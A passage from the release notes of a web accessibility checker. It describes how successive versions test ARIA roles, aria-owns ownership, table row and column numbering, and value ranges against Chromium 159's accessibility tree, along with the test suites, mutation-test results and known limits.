(26 by hand, 400 from a fixed seed: lists, listboxes, trees, tab lists, menus and groups holding
items, some inside a `<div>` or `<section>`, loose items, and lone `<div>`, `<span>`, `<button>`,
`<h2>`, link and `<li>` elements, focusable or named or not; most roles list two or three words
from the meant role and words Chromium skips or keeps, joined by spaces, tabs, line breaks or
vertical tabs, now and then glued by a comma or no-break space, in mixed case), Chromium 159's
role for each of 3,476 elements, each element's parent and its role text as Chromium's DOM holds
it. `tests/make_fallback_roles_chromium.py` rebuilds it in about 4 seconds (twice gave the same
file byte for byte); the tests only read it. The checker now builds every page and reads every
role text the way Chromium does, and gives **all 2,691** elements with a role the role Chromium
gives them (490 took a later word; 194 dropped items took a later one; 239 passed over an
unnamed `region` or `form`). The structure checks' own reading (`_ax_role`) agrees on every
element too, except 37 `doc-*` roles, which they have read as no role since `aria-v2` (axe-core's
choice, the same for one word as for several).

**Proof:** `tests/test_aria_fallback_roles.py`, 101 tests: the record matching the generator;
the parser agreeing with Chromium's DOM, role text included; every element's role; how words are
split; which words Chromium knows; the pick (case, abstract, `text`, `doc-*`, `generic`,
`directory`, commas, vertical tabs, names: `aria-label`, `title`, `aria-labelledby` to an id on
the page or not, spaces only); dropped items taking the next word; `none` and `generic`; a
`<td>` in a fallback grid; the messages (which word, why the others were passed over, problems
with the word used, nothing Chromium contradicts, one-word roles unchanged, `generic`); every
reference Python drops kept and every other read as before; an id with `&#1;` in it; findings
printed with no control codes (the message itself and both printers fed raw ESC); the real site.
`tests/test_aria_tree.py` now expects `role="tab button"` to be a tab and allows axe-core
differences only where Chromium reads a role differently (one stricter, two looser, named);
`tests/test_aria_range.py` expects the `role="slider button"` with value 150 to be flagged
(Chromium hands screen readers 100). Deliberate breaks of the fix: **21 of 21 caught** (the first
round caught 18 of 21: printing findings raw in either checker, and quoting a passed-over word
unescaped, slipped through because every older message already escapes page text, so three
tests now feed the printers and the message ESC directly).

**Limits:** what a screen reader actually says wasn't observed; Firefox and Safari weren't
asked, and only Chromium 159 was recorded. `doc-*` roles are still read as no role by the
structure checks. A role Chromium knows that axe-core's tables don't (`generic`) is read right,
but its own attributes aren't checked. A `<script>` or `<style>` holding `&#11;`-style text gets
the character here, where a browser keeps the text (no check reads that). The name rule counts
`aria-label`, `title` and `aria-labelledby` ids only; whether Chromium also counts a name from
the element's own text or a `<label>` wasn't recorded. Shadow DOM isn't
modelled.

### List items, options and tree items Chromium reads as plain text (0.5.307, `aria-v9`)

Tested in software, and every item's role checked against Chromium's own accessibility tree;
no screen reader. A limit 0.5.306 wrote down ("5 dropped items aren't understood"):

- Chromium keeps `role="listitem"`, `"option"` or `"treeitem"` only when the item's own
  `aria-owns` owner is its container (a list, listbox or tree, or a group), or the page as
  written puts it inside one. Going up the page it looks only through `<div>`, `<span>`,
  `<slot>` and custom elements with no `role`, and through `role="none"`/`"presentation"` (a
  tree item also through other tree items); `<ul>`, `<ol>`, `<menu>` and `<select>` count as
  containers. Anything else stops it, and the item is handed on as plain text with the role its
  tag gives it (`ax_object.cc`: `IsOrphanedListItem`, `IsOrphanedOption`, `IsOrphanedTreeItem`).
  The checker looked up the way axe-core does, which also looks through `<section>`, `<p>`, `<b>`
  and `<label>`, and through a wrapper an `aria-owns` moved.

On 0.5.306 (the real checker, a copy of the site, one edit to mine.html at a time) **4 of 6**
broken pages passed `a11y_check`: a list item inside a `<section>` in its list, an option inside a
`<label>` in its listbox, a tree item inside a `<b>` in its tree, and a list owning the wrapper
around its item (the 0.5.306 "not understood" case). The other two failed only for another
reason (a `<p>` straight in a `<ul>`; a wrapper with `aria-owns` inside a list).

Now `app/aria_check.py`:

- `orphaned_item` is the port of Chromium's three functions; `_ax_role` gives a dropped item the
  role its tag gives it (a `<div>` none, a `<button>` button), and the role checks use it when
  they have the owner map, so a list doesn't count a dropped item and isn't blamed for a dropped
  option;
- a dropped item that axe-core's rule already finds outside its container keeps that message;
  otherwise `parent_problem` says why Chromium drops it: the tag in the way (`role="listitem" sits
  inside <section id='s'>, and Chromium stops looking for the "list" or "group" there ...`), the
  moved wrapper (`reaches <div id='a'> only through <div id='w'>, which an aria-owns moved there
  ...`), or an owner that isn't the list (`is taken into <div id='a'> by the aria-owns of <div
  id='w'>, which isn't the "list" or "group" itself ...`);
- a list left empty only by dropped items isn't also told it's empty (one message, the item's);
- tabs and menu items are left alone (Chromium keeps them); called without the owner map, the
  checks give the old axe-core answer.

All 6 broken pages now fail with this reason, and 3 right pages (an item in `role="none"`, in a
custom element, and an item the list owns itself) pass before and after. The real site writes
no list items, options or tree items by `role`, so `a11y_check` gives the same answer as before
(12 pass, 17 notes).

**Checked against Chromium:** `tests/item_context_chromium.json` records, for 423 small pages
(23 by hand, 400 from a fixed seed: containers holding items one to three wrappers deep, the
wrappers drawn from plain and custom elements, sectioning and phrasing tags, `<fieldset>`,
`<li>`, other items and `<div>`s with `role="none"`, `"group"`, `"region"`, a made-up role,
`aria-label` or `tabindex`; about a third also move an item or wrapper with `aria-owns`), Chromium
159's role for each of 5,881 elements and each element's parent in its DOM.
`tests/make_item_context_chromium.py` rebuilds it in about 3 seconds (twice gave the same file
byte for byte); the tests only read it. The checker's parser builds every page the way Chromium
does (the generator keeps an `<li>` out of another `<li>`, which the HTML parser would close),
and the checker gives **all 2,837** items the role Chromium gives them (2,240 dropped, 91 moved by
`aria-owns`); 0.5.306 said nothing about 177 of those 2,240. Re-read with this rule, the 0.5.306
record (`tests/owned_roles_chromium.json`) agrees on every item too, the 5 "not understood"
included: they all reach their list through a moved wrapper.

**Proof:** `tests/test_aria_item_context.py`, 45 tests: the record matching the generator;
the parser agreeing with Chromium's DOM; every item's role; every dropped item named; block and
phrasing tags that stop Chromium, and what it looks through (plain, custom, `<slot>`,
`role="none"`/`"presentation"`, even with `tabindex`); list tags; options and tree items (nested
tree items); tabs and menu items untouched; an unknown role on a wrapper; owning the item vs
owning its wrapper vs a wrapper inside the list owning it; an item moved out of its list; one
message for an emptied list; a dropped item's tag role; the first real role word deciding a
wrapper; the old answer without the owner map; `<li>` untouched; the real site; the `aria-owns`
reason given on a real page instead of the tag the walk stopped at. `tests/test_aria_owned_roles.py`
now expects no unexplained items and checks every recorded item's role (34 tests). Deliberate
breaks of the fix: **16 of 16 caught** (the first round caught 13 of 16: the list still counting
dropped items, a dropped item losing its tag's role, and reading a wrapper's whole `role` as one
word slipped through, so 7 more recorded pages and 3 tests now cover them).

**Limits:** what a screen reader actually says wasn't observed; Firefox and Safari weren't
asked, and only Chromium 159 was recorded (the rule was read from Chromium's current source and
matched 159 on every page). `<select>` isn't in the recording (its parser drops other tags). A
wrapper with a role Chromium knows but this checker's tables don't (`role="generic"`) stops the
walk in both, but is also named as unknown here (0.5.308 names it as a browser-only role). A list whose role has fallback words
(`role="listitem button"`) is still read as one word by the older checks (and failed for the
fallback, as before; 0.5.308 reads it the way Chromium does: see `aria-v10` above). Shadow DOM (`<slot>` in a real shadow root) isn't modelled.

### Role checks follow `aria-owns` the way Chromium does (0.5.306, `aria-v8`)

Tested in software, and where each element ends up checked against Chromium's own
accessibility tree; no screen reader. A limit 0.5.305 wrote down ("the axe-core-style 'what a
role may hold' check (`aria-v2`) still follows `aria-owns` the way axe-core does"):

- The role checks (a list item outside a list, a list or tab list with nothing in it, a list
  holding a button) added whatever an `aria-owns` lists to the owner, but never took it away
  from where the page writes it, and counted a hidden owner, a second owner and an owner
  listing itself. Chromium does none of that.

On 0.5.305 (the real checker, a copy of the site, one edit to mine.html at a time) **4 of 4**
broken pages passed `a11y_check`: a list whose only item another list's `aria-owns` took, a
tab list whose tab a plain `<div>` took, a list item listed only by a `hidden` list (Chromium
hands it on as plain `generic`), and a menu whose item was taken out of a wrapper inside it.
And **1 right page failed**: a list blamed for a button another element had taken out of it.
A list listing itself got a second, wrong message ("holds <div id='za'> (role "list")").

Now `app/aria_check.py`:

- `parent_problem` and `children_problem` take the owner map `owns_graph` makes (`check_nodes`
  passes it), so they walk up and down the tree the way a screen reader gets it: an element
  another `aria-owns` takes is under its owner, not where it's written (`_ax_parent`), and an
  owner's items are its own children minus the ones taken away, plus the ones it takes
  (`_owned`, through `_ax_kids`, also inside role-less wrappers);
- where a page breaks ARIA's one-owner or no-loop rule, the elements left in doubt (the
  contested element, its owners, the element it's written in, and anything inside it) get no
  role message, so the rule break is the one message (`Owned.unsure`);
- an `aria-owns` listing an element that holds the owner in the page is named and ignored
  (`aria-owns lists <div id='c2'>, which holds this element in the page; a browser ignores
  that ...`), even after another `aria-owns` has moved the owner away. Chromium ignores it
  every time; `aria-v7` called it a loop, and missed it once the owner had moved;
- called without the owner map, both checks give the old axe-core answer.

All 4 broken pages now fail by name, the right page passes, and the list listing itself is
named once. The real site writes no `aria-owns`, so `a11y_check` gives the same answer as
before (12 pass, 17 notes).

**Checked against Chromium:** `tests/owned_roles_chromium.json` records, for 410 small pages (10
by hand, 400 from a fixed seed: two or three lists, tab lists, menus, listboxes and trees
holding their own items, other items, plain `<div>` wrappers, `role="group"`s and buttons, plus
loose items, with `aria-owns` on containers, wrappers and groups and some elements `hidden`),
the role Chromium 159 gives each of 3,381 elements and the element above it that has a role,
read from its accessibility tree. `tests/make_owned_roles_chromium.py` rebuilds it in about 5
seconds (twice gave the same file byte for byte); the tests only read it. On every page that
keeps ARIA's rules (349), the checker puts **all 2,813** elements under the element Chromium
puts them under (793 of them moved by `aria-owns`), and names every list item, option and
tree item Chromium drops to `generic` for having no container (282 of 287), except 5 listed by name: they
sit in their container in Chromium's tree too, but Chromium still drops them (most reach it
through a wrapper another `aria-owns` moved, but most items that do that keep their role, so
the cause isn't understood). With the ancestor rule, the 0.5.305 table record counts **655**
tables as rule-keeping (471 before), and 654 agree with Chromium; the one difference is the same
p100 as before.

**Proof:** `tests/test_aria_owned_roles.py`, 32 tests: the record matching the generator;
every element on a rule-keeping page where Chromium puts it; nothing Chromium leaves out
counted; every item Chromium drops named but the 5 listed; the 10 hand pages one by one; the
breaks above (a list emptied, a tab list emptied, a hidden owner, a button moved out, an owner
listing itself, an item taken out of a plain wrapper); rule breaks giving one message (two
owners, a loop, the list a contested button is written in, an item in a contested wrapper);
owning what holds you (ignored even once moved; a loop made only by moves still a loop); the old
axe-core answer without the owner map; the real site unchanged. `tests/test_aria_owns.py` now
compares every page with no rule break left in doubt (655 tables), and its "owning something
around itself" test expects the new message. Deliberate breaks of the fix: **14 of 14 caught**
(the first round caught 11 of 14: looking through a wrapper's page children, leaving the
written parent of a contested element out of the doubt, and checking only the element itself
for doubt slipped through, so a test now covers each).

**Limits:** what a screen reader actually says wasn't observed; Firefox and Safari weren't
asked. The 5 dropped items above aren't understood (0.5.307 found why: see `aria-v9` above). A hidden container with no items is still
told it's empty (as before; axe-core skips hidden ones). Where a page breaks ARIA's one-owner
or no-loop rule, nothing about the elements in doubt is checked except the rule break.
`aria-owns` set by a script later isn't seen.

### Rows and cells moved by `aria-owns` count where a screen reader reads them (0.5.305, `aria-v7`)

Tested in software, and which rows and cells each table holds checked against Chromium's own
accessibility tree; no screen reader. A limit every table entry since 0.5.302 wrote down
("rows added by `aria-owns` aren't followed"):

- `aria-owns` moves an element: a screen reader reads it after the owner's own children, not
  where the page writes it. The table checks read the page as written, so a row or cell moved
  into a table wasn't counted, and one moved out still was.

On 0.5.304 (the real checker, a copy of the site, one edit to mine.html at a time) **7 of 9**
broken pages passed `a11y_check`: a third row moved into a grid saying `aria-rowcount="2"`, a
cell moved into a row of a 2-column grid, a moved row numbered 1 read after row 2, a grid
moving its own row 1 to the end, a moved cell numbered 1 read after column 2, a moved row
numbered past the count, and one row listed in two grids' `aria-owns`. An eighth (a row owning
the wrapper around its own grid) failed only for a side effect. And **2 right pages failed**: a
grid that had given one of its rows to another grid, and a row that had given a cell to the
next row, were each blamed for what they no longer hold.

Now `app/aria_check.py`:

- `owns_graph` works out who owns what, the way Chromium does: ids that name nothing and repeats
  in one list are skipped, and an owner that isn't drawn (`hidden`, `display:none`, on it or
  around it) takes nothing. ARIA 1.2 allows one owner per element and no loops; where a page
  breaks that, Chromium's choice depends on more than the page shows (the record has it
  sometimes keeping the first owner and sometimes a later one), so nothing involved is moved
  and each problem is named: `<div id='r3'> is in the aria-owns of 2 elements (<div id='t'> and <div id='u'>); ARIA
  1.2 allows one owner ...`, `aria-owns lists this element itself`, and `aria-owns takes <div
  id='w'>, which already holds this element ... so the two make a loop`;
- `table_parts` follows those moves (rows into a table or row group, cells into a row, a
  wrapper bringing its rows along, an owned child moved to the end), so the row count, row and
  column order, the past-the-count rules and a row's width all use the rows and cells a screen
  reader finds there. A moved row or cell read out of order says so (`... (a screen reader reads
  them in order, and aria-owns moves this row here)`);
- in a native `<table>`, columns held by a `rowspan` from above are still measured where the
  rows are written (moving a row changes the reading order, not the screen), and a cell counts
  only in the row it's still read in.

All 9 broken pages now fail by name, and both right pages pass. The real site writes no
`aria-owns`, so `a11y_check` gives the same answer as before (12 pass, 17 notes).

**Checked against Chromium:** `tests/aria_owns_chromium.json` records, for 412 small pages (12
by hand, 400 from a fixed seed: two or three grids or native tables, row groups, wrappers, loose
rows and cells, and `aria-owns` on tables, row groups and rows naming rows, cells, wrappers,
their own children, unknown ids, repeats, themselves and things around them), the rows and
cells Chromium 159 puts in each of 1,025 tables, read from its accessibility tree
(`Accessibility.getFullAXTree`). `tests/make_aria_owns_chromium.py` rebuilds it in under 10
seconds (twice gave the same file byte for byte); the tests only read it. On every page that
keeps ARIA's rules, `table_parts` gives Chromium's answer for **470 of 471** tables (in 393
of them `aria-owns` moved something); the one difference is a chain of three moves that
puts a `<tr>`'s own table inside the table that takes it, where Chromium leaves the row out of
both (not understood; listed in the test). The 216 pages that break the rules are all named,
including one whose `aria-owns` loop left Chromium's accessibility tree with no answer at all
within 5 seconds.

**Proof:** `tests/test_aria_owns.py`, 58 tests: the record matching the generator; every table
on a rule-keeping page agreeing with Chromium but the one listed; the record really holding
moves; the silent page named; the 12 hand-written pages one by one; how moves work (after the
owner's own rows, a child moved to the end, `aria-owns` order, a row given away, a cell taken
from another row, a wrapper, a row group, a native table, unknown and repeated ids, owners not
drawn, an `aria-hidden` owner still moving things, nothing moving without the claims); the
rule breaks (two and five owners, an owner listing itself, owning something around it, two
elements owning each other, a loop through the page and a move, other moves kept); the table
numbers (the 7 table breaks with their messages, the 2 right pages and a native one, columns
held from above measured where the rows are written); the real pages writing no `aria-owns`.
Deliberate breaks of the fix: **20 of 20 caught** (the first round caught 19 of 20: measuring
held columns on the moved rows instead of the written ones slipped through, so a test now
covers it).

**Limits:** what a screen reader actually says wasn't observed; Firefox and Safari weren't
asked. Where a page breaks ARIA's one-owner or no-loop rule nothing is moved, so a table's
numbers there are checked as written (the rule break itself is named). The axe-core-style
"what a role may hold" check (`aria-v2`) still follows `aria-owns` the way axe-core does, so a
loop can add a second message there. `aria-owns` set by a script later isn't seen.

### A cell from the row above counts, and a column number can't sit left of its cell (0.5.304, `aria-v6`)

Tested in software, and the column counting checked against Chromium's own layout; no screen
reader. Two gaps 0.5.303 left:

- In a native `<table>`, a cell with `rowspan` takes up columns in the rows below it. 0.5.303
  wrote this down as a limit ("a `rowspan` from a row above (toward a later row's width) ...
  aren't followed"): a row was measured by its own cells only, so a row that sat under a
  spanning cell could be wider than `aria-colcount` and pass.
- A cell's `aria-colindex` was only compared with other numbered cells in its row. So
  `<td>a</td><td aria-colindex="1">b</td>` (b sits in column 2 or later, but says 1) and
  `<td aria-colindex="1" colspan="2">a</td><td aria-colindex="2">b</td>` (b says 2, inside a's
  span) both passed. Chromium's own code (`ui/accessibility/ax_table_info.cc`, read this
  session from the Chromium repository on GitHub) takes the larger of the written number and
  the column the cells before it reach, so the written number never reaches a screen reader.

On 0.5.303 (the real checker, a copy of the site, one edit to mine.html at a time) **7 of 7**
breaks passed `a11y_check`: a `rowspan="2"` cell under `aria-colcount="2"` with two cells in the
next row, the same with `rowspan="0"` in a `<tbody>`, a `rowspan="3" colspan="2"` header, an
unnumbered cell followed by `aria-colindex="1"`, a number inside a `colspan`, a row's
`aria-colindex="4"` repeated by its second cell, and an ARIA grid whose `aria-colspan="2"` cell
is followed by a number inside it.

Now `app/aria_check.py`:

- `row_widths` places a native table's cells the way HTML's table model does: each in the first
  free column of its row; a `rowspan` holds columns in the rows below, up to the end of its row
  group (`<thead>`, `<tbody>`, `<tfoot>`, or a run of `<tr>` straight in the table; `0` means
  all of them), never past it; rows and cells with `hidden` or `display:none` hold nothing;
  `aria-hidden` cells hold columns but aren't counted; a cell inside another element in a row is
  placed in the row, as an HTML parser would move it there. A row's width is the columns its
  visible cells cover, its own and those reaching down from above, each column once. A too-wide
  row says how many columns are held from above (`this row's cells cover 3 columns (1 of them
  held by a cell from a row above whose rowspan reaches down into this one), but its <table>
  says aria-colcount=2; ...`). ARIA grids built from `<div>`s keep the old rule (HTML's table
  model doesn't lay them out);
- a cell's `aria-colindex` can't be left of where the cells before it reach (a row's own
  `aria-colindex` counts for its first cell, as in Chromium; hidden cells aren't counted). The
  message gives the number Chromium hands on instead (`aria-colindex=1 is left of where this
  cell sits: the cells before it in this row, with their spans, already reach column 1, so
  Chromium hands screen readers 2 instead`). A cell already named by another column rule isn't
  named twice, and doesn't push the cells after it along, so one wrong number is one message.

All 7 now fail by name. The real site's three tables write none of these attributes, so
`a11y_check` gives the same answer as before.

**Checked against Chromium:** `tests/table_rows_chromium.json` records, for 611 tables (11 by
hand, 600 from a fixed seed: row groups in any order, `<caption>`, scripts between rows,
`rowspan` of `0` to `4`, huge and not-a-number, `colspan`, hidden and `display:none` rows and
cells, `aria-hidden` cells), how many columns Chromium 159 lays each of their 3,636 rows across.
It's measured on screen: each table gets a ruler row of 40 one-column cells in a `<tbody>` of its
own, and a row's count is the ruler columns covered by the cells whose height takes in the row's.
`tests/make_table_rows_chromium.py` rebuilds it in about 2 seconds (twice gave the same file byte
for byte); the tests only read it, so CI needs no browser. `row_widths` gives Chromium's count on
**all 3,357** rows Chromium lays out and leaves out all 279 it doesn't; on 1,024 of them a cell
from a row above adds columns.

**Proof:** `tests/test_aria_rowspan.py`, 77 tests: the record matching the generator; every row
agreeing with Chromium; the record really holding cells from above (at least 1,000 rows) and
`aria-hidden` cells; the 11 hand-written tables one by one; the width rule (a break named on the
right row, the held columns said only when there are some, 12 right tables passing, 7 breaks
failing, ARIA grids left to the old rule, rows HTML wouldn't place skipped, a table inside a
cell, a `<td role="none">` still pushing the cells after it along, a hidden cell holding
nothing, one message per row); the column rule (5 breaks with their messages, one wrong number
named once, the number Chromium hands on counting cells already named, the row's number for its
first cell, an ARIA grid, 8 good rows, no repeat of the going-up, before-the-row or past-the-count
messages, a hidden cell not judged); the real pages; 7 breaks failing `a11y_check` on a copy of
the site; 2,000 odd strings, 400-digit spans and 300 rows of `rowspan="0" colspan="1000"` not
crashing or taking long; 3,000 rows in under 10 seconds. Deliberate breaks of the fix: **22 of
22 caught** (the first round caught 19 of 20: a cell inside a `<div>` in a row wasn't placed by
any test; checking that in a browser showed the parser moves such a cell into the row, so the
code now places it, a test covers it, and two more breaks about cells with other roles were
added and caught).

**Limits:** what a screen reader actually says wasn't observed, and Chromium's own column
numbers for each cell weren't recorded (its DevTools tree doesn't show them); the column rule
rests on reading Chromium's source, not on a recorded answer. Firefox and Safari weren't asked.
Chromium's code shows it counts a column held from above toward the next cell's number only in
some cases; this check doesn't name that (it never claims more than the lower bound). This
checker's parser doesn't move elements out of a table the way a browser does, so a cell inside
a hidden `<div>` in a row is treated as hidden (a browser moves it out and shows it). Rows added
by `aria-owns` and numbers set by scripts still aren't followed.

### Table spans and row numbers read the way the ARIA spec says (0.5.303, `aria-v5`)

Tested in software; no screen reader, and no browser's own reading of these numbers
(Chromium's DevTools accessibility tree still shows no row or column numbers or spans, checked
again here). 0.5.302 wrote down that WAI-ARIA 1.2 hadn't been re-read; this time it was (W3C
Recommendation, 6 June 2023, section 6.7). It showed one rule `aria-v4` had backwards and
three it didn't check:

- On a native table cell (`<td>`/`<th>`) the spec says authors SHOULD use the HTML
  `colspan`/`rowspan`, and if both are present browsers "MUST ignore the value of
  aria-colspan" (and `aria-rowspan`). `aria-v4` let `aria-colspan` win. So a `<td colspan="1"
  aria-colspan="5">` in a 2-column table was failed as "6 columns" (a browser counts 2), and a
  `<td colspan="9" aria-colspan="2">` in a 3-column table was passed (a browser counts 10).
- A cell's `aria-rowindex` that differs from its row's wasn't noticed (a cell starts in the row
  that holds it; a cell spanning rows "MUST" take "the start of the span").
- `aria-colindex` on a row (1.2 allows it: the row's cells then sit in columns from there on)
  wasn't read at all. The spec allows it only "if there are no cells which span more than one
  row or column"; otherwise authors SHOULD number each cell.

On 0.5.302, with one edit to mine.html at a time on a copy of the site, **8 of 8** new breaks
passed `a11y_check`: `aria-colspan="3"` on a `<td colspan="2">`, `aria-rowspan="4"` on a
`<th rowspan="2">`, `aria-colspan="2"` on a `<td>` with no `colspan`, a cell saying row 3 in a
row saying 2, a row starting at column 5 of 3, a row starting at column 3 with 3 cells in a
4-column table, a cell saying column 2 in a row starting at 4, and a row-level `aria-colindex`
with a `colspan="2"` cell. A ninth (the `colspan="1" aria-colspan="5"` one above) was failed
for the wrong reason.

Now `app/aria_check.py`:

- reads a `<td>`/`<th>`'s span from `colspan` (digits, 1 to 1000) and `rowspan` (digits, 0
  meaning "the rest of the row group", up to 65534), the way HTML does, and `aria-colspan`/
  `aria-rowspan` only on cells that aren't `<td>`/`<th>`;
- names an `aria-colspan`/`aria-rowspan` on a `<td>`/`<th>` that says something different
  from what the browser uses (`aria-colspan=3 on a <td> is ignored ..., and this cell has
  colspan=2; a screen reader is told 2, so write colspan="3" instead`); saying the same thing
  twice is left alone;
- names a cell whose `aria-rowindex` isn't its row's;
- for a row's `aria-colindex`: not past `aria-colcount`, its cells counted from it not past
  it either, no cell numbered before it, and no cell in that row spanning more than one row or
  column.

All 9 now fail by name, each on the cell or row holding the problem. The real site's three
tables write none of these attributes, so `a11y_check` gives the same answer as before.

**Proof:** `tests/test_aria_span.py`, 42 tests: mismatched and matching spans (including
`rowspan="0"`, `"02"` and HTML's 1000/65534 caps), a bad ARIA value left to `aria-v1`, widths
counted the HTML way, `aria-colspan` still counted on ARIA-only cells, a `<td role="gridcell">`
still a native cell, a cell's row number above or below its row's, a row's `aria-colindex`
fitting, past the count, its cells running past it (also when only the first cell has a
number), a cell before it, each kind of spanning cell, `-1` counts, hidden rows and cells, one
problem named once, the real pages, three breaks failing `a11y_check` on a copy of the site,
and 2,000 odd strings not crashing. In `tests/test_aria_table.py` the old "`aria-colspan` wins"
test now checks the spec's rule, and one good table that relied on it now uses `colspan`.
Deliberate breaks of the fix: **18 of 18 caught** (the first round caught 16: a cell's row
number compared with "greater than" instead of "different", and a row's start not counted when
its first cell has its own number, now each have a test).

**Limits:** what a screen reader says for a mismatched span or number wasn't observed (no
screen reader here, and Chromium's DevTools tree doesn't expose these). Rows added by
`aria-owns`, a `rowspan` from a row above (toward a later row's width; followed since 0.5.304,
`aria-v6` above) and numbers set by scripts still aren't followed. The spec's "contiguous columns" condition for a row-level
`aria-colindex` isn't checked beyond what the rules above catch.

### A table's row and column numbers agree with its own counts (0.5.302, `aria-v4`)

Tested in software, and against axe-core 4.14.1 in Chromium 159 here; no screen reader, and
no browser's own reading of these numbers (Chromium's DevTools accessibility tree doesn't
show them). A big table shown a window at a time tells a screen reader where it is with four
numbers: the full table's size (`aria-rowcount`, `aria-colcount`, `-1` when it isn't known)
and each row's or cell's place in it (`aria-rowindex`, `aria-colindex`). On 0.5.301, with one
edit to mine.html at a time on a copy of the site, **7 of 7** of these passed `a11y_check`:
a table saying 1 row while 2 are on the page, a row numbered 7 in a grid of 3, rows numbered
4 then 2, a cell in column 9 of a 2-column grid, a cell starting at column 2 and spanning 3
in a 3-column table, two cells both in column 3, and a row of 3 cells in a 2-column table.
axe-core called **none** of them a violation.

Now `app/aria_check.py` also checks (standard library only, run by `a11y_check` on every
page and by `python -m app.aria_check page.html` on its own), on every `table`, `grid` and
`treegrid` (a `<table>` too, unless it's `role="none"`):

- `aria-rowcount` isn't smaller than the rows already on the page (rows hidden from screen
  readers, say filtered out, aren't counted), and no row's cells cover more columns than
  `aria-colcount` (`aria-colspan`, else a `<td>`/`<th>`'s own `colspan`, read the way HTML
  does; since 0.5.303 a `<td>`/`<th>`'s `colspan` wins, as the spec says, `aria-v5` above);
- no `aria-rowindex` (on a row or a cell) is past `aria-rowcount`, and no `aria-colindex`,
  with its span, is past `aria-colcount`;
- row numbers go up down the table, and column numbers go up across each row (each one is
  compared with the highest before it, so one wrong number is named once, not every number
  after it).

A count of `-1`, or one that `aria-v1` already fails (`abc`, `" 3"`), means "not known", so
only the order rules apply. Rows are found looking down from the table through elements with
no role, `rowgroup` and `group`; a table inside a cell keeps its own rows. The problem is
named on the row or cell that holds the wrong number, e.g.
`<tr>: this row's cells cover 3 columns, but its <table> says aria-colcount=2`.

The real site's three tables (litepaper, tokenomics, Meme Lab) write none of these numbers,
so `a11y_check` gives the same answer as before: 12 pass, 17 notes, 0 failures.

**Proof:** `tests/test_aria_table.py`, 57 tests: no problem on any real page and the real
tables really walked; the 7 breaks on a copy of the site, each failing for its own reason and
nothing else (all 7 passed on 0.5.301); 8 good tables passing (a 500-row grid shown a window
at a time, `-1` counts, a filtered-out hidden row, a gap in row numbers, a table inside a
cell, a treegrid, spans that fit); a break on your homepage giving a note, not a failure; the
command's exit codes; the rules one at a time (counts unknown or invalid, thead/tbody/tfoot,
rows through plain elements and groups, rows under another role not counted, presentational
tables, hidden rows and cells, `colspan` read like HTML, `aria-colspan` winning (turned round in 0.5.303), nesting,
capital-letter roles); a 20,000-row table in under 10 seconds; 400-digit numbers and 2,000
odd strings not crashing. Deliberate breaks of the fix: **18 of 18 caught** (the first round
caught 14: equal row numbers, column order against the highest so far, a grid straight
inside a grid, and cells inside a `group` in a row now each have a test).

**Limits:** the rules follow WAI-ARIA 1.2's definitions of these four attributes as I know
them; the spec page couldn't be fetched in this unattended run, so its exact wording wasn't
re-read. What a screen reader actually says for a wrong number wasn't observed (no screen
reader here, and Chromium's DevTools tree doesn't expose these numbers). Rows moved into a
table by `aria-owns` aren't followed; a `rowspan` from a row above isn't counted toward a
later row's width (so a too-wide row can slip through, never a false failure); numbers a
script sets later aren't seen.

### Numbers that must agree, checked against what Chromium hands a screen reader (0.5.301, `aria-v3`)

Tested in software, and against Chromium 159's accessibility tree and axe-core 4.14.1 here;
no screen reader. A slider, progress bar, scroll bar, meter, focusable separator or spin
button tells a screen reader three numbers: the lowest (`aria-valuemin`), the highest
(`aria-valuemax`) and the current one (`aria-valuenow`). If the current one is outside the
range, Chromium doesn't pass it on: it quietly hands the screen reader the nearest end, so a
fan "at 50 of 10" is read as 10, and a progress bar at 150 (no max written, so 100) as 100.
On 0.5.300, with one edit to mine.html at a time on a copy of the site, **11 of 11** of these
passed `a11y_check`: a slider above its max and one below its min, a progress bar at 150 and
one at -3 (no range written), a range whose max is below its min, a slider whose only bound
(`aria-valuemin="200"`) is above the default max, a meter over, a spin button under, a scroll
bar at 101, and a list item "7 of 3" and "1 of 0". axe-core has no rule for any of them.

Now `app/aria_check.py` also checks (standard library only, run by `a11y_check` on every
page and by `python -m app.aria_check page.html` on its own):

- on an explicit `slider`, `scrollbar`, `progressbar`, `meter`, focusable `separator` or
  `spinbutton` role, the highest value isn't below the lowest, and `aria-valuenow` lies
  between them. A bound the page doesn't write is the one Chromium uses: 0 and 100, except a
  spin button, whose range stays open on any side the page doesn't set. A separator nobody
  can focus has no value at all (Chromium gives it none), so it isn't read;
- `aria-posinset` isn't past `aria-setsize` ("item 7 of 3"), unless the size is `-1`, which
  ARIA keeps for "not known".

Native `<input>`, `<progress>` and `<meter>` are left out (their own `min`/`max`/`value` are
what the browser reads), and so are values `aria-v1` already fails (`" 5"`, `1e3`).

**Checked against Chromium:** `tests/aria_range_chromium.json` records, for 2,420 elements (20
by hand, 2,400 from a fixed seed: every range role, focusable or not, `<div>` or `<span>`, any
mix of the three numbers, decimals, negatives and a few values that aren't numbers), the
lowest, highest and current number Chromium's accessibility tree gives it, and axe-core's
violations; `tests/make_aria_range_chromium.py` rebuilds it in seconds, and the tests only read
it, so CI needs no browser. On every element whose numbers are clean, the check fails it
**exactly** when Chromium changes the number or its range runs backwards; every number
Chromium changes on the rest is already failed by `aria-v1`. axe-core called none of the
out-of-range ones a violation. **Limits:** only Chromium was asked (no Firefox or Safari here,
and no screen reader); `aria-posinset`/`aria-setsize` aren't in Chromium's tree as this
records it, so that rule follows ARIA as MDN quotes it, not a recorded browser answer;
`aria-rowindex`/`aria-colindex` against a table's `aria-rowcount`/`aria-colcount` aren't
checked; numbers a script sets later aren't seen.

### Roles that only make sense together read together (0.5.300, `aria-v2`)

Tested in software, and against axe-core 4.14.1 in Chromium 159 here; no screen reader. Some
ARIA roles mean nothing alone: a `tab` belongs in a `tablist`, a `listitem` in a `list`, an
`option` in a `listbox`, a `cell` in a `row`; and a `tablist`, `list`, `menu`, `tree`, `grid`
or `table` must hold its items and nothing else a screen reader would count. Get it wrong and
a screen reader says "tab" with no idea which set it's in, or "list, 0 items" over a list you
can see. `aria-v1` read each element on its own, so on 0.5.299, with one edit to mine.html at a
time on a copy of the site, **12 of 12** of these passed `a11y_check`: a lone `role="tab"`, an
empty `tablist`, a link inside a `tablist`, a `listitem` outside any list, a `list` holding
only a plain `<div>`, a `<button>` inside a `list`, a `role="cell"` in a `role="presentation"`
table, an `option` outside a `listbox`, a `menuitem` or `treeitem` in a `group` with no `menu`
or `tree` around it, an empty `row`, and a `tablist` whose only tab is `hidden`. axe-core
called 10 of them violations and asked a person about the other 2 (the empty tablist and the
one whose only tab is hidden).

